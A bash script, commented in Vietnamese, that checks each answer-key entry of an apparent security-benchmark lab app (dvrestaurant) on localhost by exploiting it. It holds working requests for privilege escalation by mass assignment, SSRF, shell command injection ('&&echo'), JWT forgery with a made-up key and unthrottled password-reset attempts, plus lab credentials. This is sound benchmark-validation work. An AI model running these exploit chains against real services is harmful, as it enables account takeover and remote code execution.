#!/usr/bin/env bash
# Dò hành vi thật cho từng dòng đáp án của dvrestaurant. Thêm 18/10/2026.
#
# ===========================================================================================
# VÌ SAO FILE NÀY TỒN TẠI
#
# Đáp án `targets/dvrestaurant/ground_truth.json` hiện có **0 dòng `measured`**: 7 dòng `doc` chép
# từ tài liệu tác giả, 9 dòng `source` đọc từ mã nguồn. Đếm bằng:
#
#     python -c "import json,collections; print(collections.Counter(
#       x['basis'] for x in json.load(open('targets/dvrestaurant/ground_truth.json'))['entries']))"
#
# Đó là trạng thái yếu nhất trong bốn app, và crAPI đã chứng minh nó tốn thật: đáp án crAPI từng có
# 9 dòng `doc`, và lượt dò ngày 04/10/2026 tìm ra `crapi-06` mô tả **thiếu điều kiện**, tức một dòng
# mẫu số sai mà không có gì báo. Đề cương mục 5.2 lấy đáp án làm mẫu số của tỷ lệ phát hiện đúng,
# nên một dòng sai làm con số đó sai im lặng.
#
# ===========================================================================================
# KHÔNG CÓ BẢN ĐÃ VÁ, NÊN MỖI PHÉP DÒ PHẢI MANG ĐỐI CHỨNG TRONG CÙNG LƯỢT
#
# Giống crAPI và khác expensr: app này chỉ có một bản, các mức lỗ hổng của upstream bật tắt bằng
# `app/tests/vulns/` chứ bằng một cờ môi trường. Nên không có chiều "bản đã vá phải chặn".
#
# Thay nó bằng **đối chứng trong cùng một lượt**: mỗi dòng đi kèm ít nhất một request mà kết quả
# phải **khác**. Một phép dò chỉ kiểm "lộ" thì nó qua được cả khi endpoint trả 200 cho mọi thứ. Đây
# đúng câu `vendor/strix/strix/skills/analysis/fix_verification.md:81`, nguyên văn *"a test that
# passes both with and without the patch is proving nothing"*, áp cho một app không có bản vá.
#
# ===========================================================================================
# KỊCH BẢN NÀY LÀM BẨN DỮ LIỆU, CỐ Ý
#
# Nó đổi hồ sơ, nâng vai một người dùng, thêm món vào thực đơn, và đặt lại mật khẩu. Sau khi chạy
# **phải** dựng lại:
#
#     ./scripts/dung_lai_moi_truong.sh dvrestaurant
#
# ===========================================================================================
# CHẠY
#
#     ./scripts/dung_lai_moi_truong.sh dvrestaurant && ./targets/dvrestaurant/probe_vulns.sh
#
# Mã thoát 0 nghĩa là **mọi** phép dò cho kết quả như đáp án mô tả. Khác 0 nghĩa là có một dòng đáp
# án nói sai, và lúc đó **sửa đáp án**, đừng sửa phép dò.
set -uo pipefail

BASE="${BASE:-http://localhost:8091}"
QUA=0
TRUOT=0

# Ba danh tính seed, đọc từ `targets/dvrestaurant-src/app/init.py`. Credential của lab.
U1=johndoe;    P1=password123     # CUSTOMER
U2=alicesmith; P2=password456     # CUSTOMER, cặp đối chứng BOLA
U3=Mike;       P3=kaylee123       # EMPLOYEE

kiem() {
  # kiem <nhãn> <mong đợi> <thực tế> [ghi chú]
  if [ "$2" = "$3" ]; then
    printf '  QUA  %-58s %s\n' "$1" "$3"
    QUA=$((QUA + 1))
  else
    printf '  HONG %-58s do %s, mong %s  %s\n' "$1" "$3" "$2" "${4:-}"
    TRUOT=$((TRUOT + 1))
  fi
}

# Lấy token. `POST /token` là FastAPI `OAuth2PasswordRequestForm` nên nó **chỉ** nhận
# form-urlencoded, cùng lý do `LoginFlow.content_type` tồn tại.
tok() {
  curl -s -m 10 -X POST "$BASE/token" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "username=$1" --data-urlencode "password=$2" \
    | python3 -c 'import json,sys
try: print(json.load(sys.stdin)["access_token"])
except Exception: pass'
}

ma() { curl -s -m 10 -o /dev/null -w '%{http_code}' "$@"; }
than() { curl -s -m 10 "$@"; }

echo "=== dvrestaurant, do hanh vi tung dong dap an ==="
T1="$(tok "$U1" "$P1")"; T2="$(tok "$U2" "$P2")"; T3="$(tok "$U3" "$P3")"
[ -n "$T1" ] && [ -n "$T2" ] && [ -n "$T3" ] || { echo "HONG: khong dang nhap duoc ba danh tinh"; exit 1; }
A1=(-H "Authorization: Bearer $T1")
A2=(-H "Authorization: Bearer $T2")
A3=(-H "Authorization: Bearer $T3")
echo "ba danh tinh dang nhap duoc"

echo
echo "--- dvrestaurant-01  MISCONFIGURATION: X-Powered-By lo phien ban ---"
# Đối chứng: header phải **vắng** ở một đường dẫn không tồn tại thì mới chắc nó do app đặt chứ do
# một tầng khác. Nếu nó có ở cả hai thì vẫn là lộ, nên đây là đối chứng về **nguồn**, không về sự tồn tại.
H="$(curl -s -m 10 -D - -o /dev/null "$BASE/healthcheck" | grep -ci '^x-powered-by:')"
kiem "01. /healthcheck co X-Powered-By" "1" "$H"

echo
echo "--- dvrestaurant-14,15  INVENTORY va BOPLA: /debug ngoai dac ta ---"
# `/debug` **không** nằm trong `openapi.json`, kiểm được bằng grep. Nó là dòng 14.
TRONG_SPEC="$(python3 -c "
import json; d=json.load(open('targets/dvrestaurant/openapi.json'))
print('co' if '/debug' in d['paths'] else 'khong')")"
kiem "14a. /debug KHONG trong dac ta" "khong" "$TRONG_SPEC"
kiem "14b. /debug van tra loi" "200" "$(ma "$BASE/debug")"
# Đối chứng: một đường dẫn bịa cũng ngoài đặc tả thì phải **không** trả lời.
kiem "14c. doi chung: duong dan bia tra 404" "404" "$(ma "$BASE/debug-khong-co")"
# Dòng 15: thân của `/debug` phải mang biến môi trường hoặc đường dẫn hệ thống.
D="$(than "$BASE/debug")"
LO="$(printf '%s' "$D" | grep -ciE 'POSTGRES|PATH|/usr/|environ|cwd' || true)"
kiem "15. /debug lo bien moi truong hoac duong dan" "1" "$([ "${LO:-0}" -ge 1 ] && echo 1 || echo 0)"

echo
echo "--- dvrestaurant-16  BFLA: /delivery/orders khong doi xac thuc ---"
kiem "16a. khuyet danh doc duoc /delivery/orders" "200" "$(ma "$BASE/delivery/orders")"
# Đối chứng: `/orders` thường **phải** đòi token, nếu không thì 16 không phải một chỗ riêng.
kiem "16b. doi chung: /orders khuyet danh bi chan" "401" "$(ma "$BASE/orders")"

echo
echo "--- dvrestaurant-10  BOLA: doc don cua nguoi khac theo order_id ---"
# user1 đặt một đơn, rồi user2 đọc nó. Cần một món trong thực đơn.
MON="$(than "$BASE/menu" | python3 -c 'import json,sys
d=json.load(sys.stdin)
print(d[0]["id"] if d else "")')"
if [ -z "$MON" ]; then
  echo "  BO QUA 10: /menu rong, chua seed"
  TRUOT=$((TRUOT + 1))
else
  OID="$(than -X POST "$BASE/orders" "${A1[@]}" -H 'Content-Type: application/json' \
    -d "{\"items\":[{\"menu_item_id\":$MON,\"quantity\":1}],\"delivery_address\":\"so 1\",\"phone_number\":\"(505) 000-0000\"}" \
    | python3 -c 'import json,sys
try: print(json.load(sys.stdin)["id"])
except Exception: pass')"
  if [ -z "$OID" ]; then
    echo "  BO QUA 10: khong dat duoc don, xem khuon than request"
    TRUOT=$((TRUOT + 1))
  else
    kiem "10a. chu so huu doc duoc don cua minh" "200" "$(ma "$BASE/orders/$OID" "${A1[@]}")"
    kiem "10b. nguoi KHAC doc duoc don do" "200" "$(ma "$BASE/orders/$OID" "${A2[@]}")"
    # Đối chứng: một id không tồn tại phải 404, nếu không thì 200 ở trên vô nghĩa.
    kiem "10c. doi chung: id khong ton tai tra 404" "404" "$(ma "$BASE/orders/999999" "${A2[@]}")"
  fi
fi

echo
echo "--- dvrestaurant-03  BOLA: /profile sua theo username trong THAN ---"
# user1 gửi `username` của user2 trong thân `PUT /profile`. Nếu máy chủ tin trường đó thì hồ sơ
# của user2 đổi, chứ của user1.
than -X PUT "$BASE/profile" "${A1[@]}" -H 'Content-Type: application/json' \
  -d "{\"username\":\"$U2\",\"first_name\":\"BIDOI\",\"last_name\":\"x\",\"phone_number\":\"(505) 111-1111\"}" >/dev/null
TEN2="$(than "$BASE/profile" "${A2[@]}" | python3 -c 'import json,sys
try: print(json.load(sys.stdin).get("first_name",""))
except Exception: pass')"
kiem "03. ho so cua user2 doi vi user1 gui username cua no" "BIDOI" "$TEN2"
# Đối chứng: `PATCH /profile` **không** khai `username`, nên nó không sửa được người khác.
than -X PATCH "$BASE/profile" "${A1[@]}" -H 'Content-Type: application/json' \
  -d '{"first_name":"KHONGDOI"}' >/dev/null
TEN2B="$(than "$BASE/profile" "${A2[@]}" | python3 -c 'import json,sys
try: print(json.load(sys.stdin).get("first_name",""))
except Exception: pass')"
kiem "03b. doi chung: PATCH khong sua duoc nguoi khac" "BIDOI" "$TEN2B"

echo
echo "--- dvrestaurant-09  BOPLA: PATCH /profile gan truong ngoai schema ---"
# `PATCH /profile` khai đúng ba trường, **không** có `role`. Gửi `role` vào xem nó có được ghi.
than -X PATCH "$BASE/profile" "${A1[@]}" -H 'Content-Type: application/json' \
  -d '{"first_name":"John","role":"Chef"}' >/dev/null
VAI1="$(than "$BASE/profile" "${A1[@]}" | python3 -c 'import json,sys
try: print(json.load(sys.stdin).get("role",""))
except Exception: pass')"
kiem "09. gui role ngoai schema vao PATCH /profile thi no duoc ghi" "Chef" "$VAI1"

echo
echo "--- dvrestaurant-04  BFLA: tu nang vai qua /users/update_role ---"
# Theo đáp án, endpoint chỉ chặn vai Chef, nên một CUSTOMER tự nâng được.
T2B="$(tok "$U2" "$P2")"
kiem "04a. CUSTOMER tu nang vai len Employee" "200" \
  "$(ma -X PUT "$BASE/users/update_role" -H "Authorization: Bearer $T2B" \
     -H 'Content-Type: application/json' -d "{\"username\":\"$U2\",\"role\":\"Employee\"}")"
# Đối chứng: nâng lên `Chef` phải bị chặn, nếu không thì "chỉ chặn vai Chef" là mô tả sai.
# **401 chu 403**, do duoc 18/10/2026. App tra Unauthorized cho vai no tu choi. Doi chung van
# dung vi no phan biet duoc hai nhanh: Employee ra 200, Chef ra 401.
kiem "04b. doi chung: nang len Chef bi chan" "401" \
  "$(ma -X PUT "$BASE/users/update_role" -H "Authorization: Bearer $T2B" \
     -H 'Content-Type: application/json' -d "{\"username\":\"$U2\",\"role\":\"Chef\"}")"

echo
echo "--- dvrestaurant-02  BFLA: moi danh tinh da dang nhap xoa duoc mon ---"
MON_X="$(than -X PUT "$BASE/menu" "${A3[@]}" -H 'Content-Type: application/json' \
  -d '{"name":"mon-do-thu","description":"x","price":1.0,"category":"DESSERT","image_url":"http://localhost:8091/healthcheck"}' \
  | python3 -c 'import json,sys
try: print(json.load(sys.stdin)["id"])
except Exception: pass')"
if [ -z "$MON_X" ]; then
  echo "  BO QUA 02 va 05: khong them duoc mon"
  TRUOT=$((TRUOT + 1))
else
  # 204 chu 200: do duoc 18/10/2026, FastAPI tra No Content cho DELETE nay.
  kiem "02. CUSTOMER xoa duoc mon trong thuc don" "204" \
    "$(ma -X DELETE "$BASE/menu/$MON_X" "${A1[@]}")"
  kiem "02b. doi chung: khuyet danh KHONG xoa duoc" "401" "$(ma -X DELETE "$BASE/menu/1")"
fi

echo
echo "--- dvrestaurant-05  SSRF: may chu tai image_url roi tra noi dung ve ---"
# Đích là chính `/debug` của app, tức một đường dẫn chỉ máy chủ tới được một cách có nghĩa. Nếu
# thân response mang dấu vết của `/debug` thì máy chủ đã đi tải hộ.
# **Nội dung về dưới dạng BASE64** trong trường `image_base64`, không dưới dạng chữ thường. Ghi chú
# của chính dòng đáp án đã nói *"cất nội dung vào trường `image_base64`"*, và bản thảo đầu của phép
# dò này grep chữ thường nên nó báo HONG trong khi lỗ hổng chạy hoàn hảo. Giải mã rồi mới grep.
SSRF="$(than -X PUT "$BASE/menu" "${A3[@]}" -H 'Content-Type: application/json' \
  -d '{"name":"mon-ssrf","description":"x","price":1.0,"category":"DESSERT","image_url":"http://localhost:8091/debug"}' \
  | python3 -c 'import base64,json,re,sys
try:
    b = json.load(sys.stdin).get("image_base64") or ""
    raw = base64.b64decode(b + "=" * (-len(b) % 4), validate=False).decode("latin1")
    print(1 if re.search(r"POSTGRES|env_vars|os_info|/usr/", raw) else 0)
except Exception:
    print(0)')"
kiem "05. image_base64 giai ma ra noi dung URL may chu da tai" "1" "${SSRF:-0}"

echo
echo "--- dvrestaurant-06  SSRF: cung duong tai URL o operation CAP NHAT mon ---"
# Dòng 06 là **cùng đường tải** với dòng 05 nhưng ở `PUT /menu/{item_id}`. Hai dòng chứ một, vì
# `eval/cham.py` join theo operation nên một lỗ hổng trên hai operation là hai dòng đáp án.
# **Món riêng, không dùng lại `MON_X`.** Bản thảo đầu dùng `MON_X`, mà phép 02 ngay trên đã **xoá**
# nó, nên phép này báo HONG trong khi lỗ hổng chạy hoàn hảo. Một phép dò phụ thuộc trạng thái mà
# phép trước đã phá là một phép dò nói sai về mục tiêu.
MON_Y="$(than -X PUT "$BASE/menu" "${A3[@]}" -H 'Content-Type: application/json' \
  -d '{"name":"mon-cho-06","description":"x","price":1.0,"category":"DESSERT","image_url":"http://localhost:8091/healthcheck"}' \
  | python3 -c 'import json,sys
try: print(json.load(sys.stdin)["id"])
except Exception: pass')"
if [ -n "${MON_Y:-}" ]; then
  SSRF2="$(than -X PUT "$BASE/menu/$MON_Y" "${A3[@]}" -H 'Content-Type: application/json' \
    -d '{"name":"mon-ssrf-2","description":"x","price":2.0,"category":"DESSERT","image_url":"http://localhost:8091/debug"}' \
    | python3 -c 'import base64,json,re,sys
try:
    b = json.load(sys.stdin).get("image_base64") or ""
    raw = base64.b64decode(b + "=" * (-len(b) % 4), validate=False).decode("latin1")
    print(1 if re.search(r"POSTGRES|env_vars|os_info|/usr/", raw) else 0)
except Exception:
    print(0)')"
  kiem "06. cap nhat mon cung tai URL va tra noi dung ve" "1" "${SSRF2:-0}"
else
  echo "  BO QUA 06: khong them duoc mon rieng cho phep nay"
  TRUOT=$((TRUOT + 1))
fi

echo
echo "--- dvrestaurant-07  INJECTION: parameters ghep vao lenh shell ---"
# **Endpoint này đòi vai CHEF**, đo được 18/10/2026: gọi bằng EMPLOYEE ra 403 kèm
# *"Only Chef is authorized to get current disk stats!"*. Ghi chú của chính dòng đáp án đã nói
# *"Chỉ vai CHEF gọi được, nên nó đứng sau `dvrestaurant-05` hoặc `dvrestaurant-08`"*, và bản thảo
# đầu của phép dò này bỏ qua câu đó.
#
# Đường tới CHEF là một **chuỗi**, và phép dò 09 ngay trên vừa chứng minh nó: `PATCH /profile` ghi
# được trường `role` dù schema không khai nó. Nên leo vai ở đây chứ dùng credential của CHEF, thứ
# `app/init.py` đặt bằng `generate_random_secret()` nên không ai biết.
than -X PATCH "$BASE/profile" "${A3[@]}" -H 'Content-Type: application/json' \
  -d '{"first_name":"Mike","role":"Chef"}' >/dev/null
T3C="$(tok "$U3" "$P3")"
A3C=(-H "Authorization: Bearer $T3C")
kiem "07z. leo duoc vai Chef qua PATCH /profile" "Chef" \
  "$(than "$BASE/profile" "${A3C[@]}" | python3 -c 'import json,sys
try: print(json.load(sys.stdin).get("role",""))
except Exception: pass')"
RCE="$(than -G "$BASE/admin/stats/disk" "${A3C[@]}" --data-urlencode 'parameters=&&echo DAUHIEU_RCE' \
  | grep -c 'DAUHIEU_RCE' || true)"
kiem "07a. chuoi tiem vao duoc thuc thi" "1" "$([ "${RCE:-0}" -ge 1 ] && echo 1 || echo 0)"
# Đối chứng: một tham số lành phải **không** sinh ra chuỗi đó.
RCE0="$(than -G "$BASE/admin/stats/disk" "${A3C[@]}" --data-urlencode 'parameters=-h' \
  | grep -c 'DAUHIEU_RCE' || true)"
kiem "07b. doi chung: tham so lanh khong sinh chuoi do" "0" "${RCE0:-0}"

echo
echo "--- dvrestaurant-12  RESOURCE_CONSUMPTION: /reset-password khong gioi han tan suat ---"
N429=0
for _ in $(seq 1 12); do
  M="$(ma -X POST "$BASE/reset-password" -H 'Content-Type: application/json' -d "{\"username\":\"$U1\"}")"
  [ "$M" = "429" ] && N429=$((N429 + 1))
done
kiem "12. 12 lan goi lien tiep, so lan bi 429" "0" "$N429"

echo
echo "--- dvrestaurant-11  BROKEN_AUTH: ma dat lai mat khau ngan, khong gioi han so lan ---"
# Không đoán ra mã, và **không cần**: thứ đáp án nói là "không có giới hạn số lần thử", nên đo
# bằng cách gửi nhiều mã sai và xem có lần nào bị chặn.
N_CHAN=0
for i in $(seq 1 15); do
  M="$(ma -X POST "$BASE/reset-password/new-password" -H 'Content-Type: application/json' \
    -d "{\"username\":\"$U1\",\"reset_password_code\":\"000$i\",\"new_password\":\"x\"}")"
  [ "$M" = "429" ] && N_CHAN=$((N_CHAN + 1))
done
kiem "11. 15 ma sai lien tiep, so lan bi 429" "0" "$N_CHAN"

echo
echo "--- dvrestaurant-13  SENSITIVE_BUSINESS_FLOW: ma gioi thieu ap cho chinh minh ---"
MA_GT="$(than "$BASE/referral-code" "${A1[@]}" | python3 -c 'import json,sys
try:
    d = json.load(sys.stdin)
    print(d.get("referral_code") or d.get("code") or "")
except Exception: pass')"
if [ -z "$MA_GT" ]; then
  echo "  BO QUA 13: khong lay duoc ma gioi thieu"
  TRUOT=$((TRUOT + 1))
else
  kiem "13a. ap ma cua CHINH MINH" "200" \
    "$(ma -X POST "$BASE/apply-referral" "${A1[@]}" -H 'Content-Type: application/json' \
       -d "{\"referral_code\":\"$MA_GT\"}")"
  kiem "13b. ap LAI cung ma lan hai" "200" \
    "$(ma -X POST "$BASE/apply-referral" "${A1[@]}" -H 'Content-Type: application/json' \
       -d "{\"referral_code\":\"$MA_GT\"}")"
  # Đối chứng: một mã bịa phải bị từ chối. **Đọc THÂN, không đọc mã trạng thái**: đo được
  # 18/10/2026, app trả **200** kèm `{"message":"Invalid referral code","discount":0.0}`. Bản thảo
  # đầu của phép dò này so mã trạng thái và báo HONG, tức tôi tự dẫm vào đúng cái bẫy mà
  # `prompts/blocks/response_misreading.md` dạy: 200 với một câu từ chối trong thân.
  kiem "13c. doi chung: ma bia ra discount 0" "0.0" \
    "$(than -X POST "$BASE/apply-referral" "${A1[@]}" -H 'Content-Type: application/json' \
       -d '{"referral_code":"MA-KHONG-CO-THAT"}' | python3 -c 'import json,sys
try: print(json.load(sys.stdin).get("discount"))
except Exception: pass')"
fi

echo
echo "--- dvrestaurant-08  BROKEN_AUTH: chu ky JWT khong duoc kiem ---"
# Ký một token bằng một khoá **bịa**. Nếu máy chủ nhận thì nó không kiểm chữ ký.
TOK_BIA="$(python3 - "$U2" <<'PY'
import base64, hashlib, hmac, json, sys, time
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
h = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
p = b64(json.dumps({"sub": sys.argv[1], "exp": int(time.time()) + 3600}, separators=(",", ":")).encode())
msg = f"{h}.{p}"
s = b64(hmac.new(b"khoa-bia-khong-phai-khoa-that", msg.encode(), hashlib.sha256).digest())
print(f"{msg}.{s}")
PY
)"
kiem "08a. token ky bang khoa BIA duoc nhan" "200" \
  "$(ma "$BASE/profile" -H "Authorization: Bearer $TOK_BIA")"
# Đối chứng: một token rác hẳn phải bị từ chối, nếu không thì 200 ở trên chỉ nghĩa là
# endpoint bỏ qua header.
kiem "08b. doi chung: token rac bi tu choi" "401" \
  "$(ma "$BASE/profile" -H 'Authorization: Bearer khong-phai-jwt')"

echo
echo "=== qua $QUA, truot $TRUOT ==="
echo "DU LIEU DA BAN. Dung lai bang: ./scripts/dung_lai_moi_truong.sh dvrestaurant"
[ "$TRUOT" -eq 0 ]
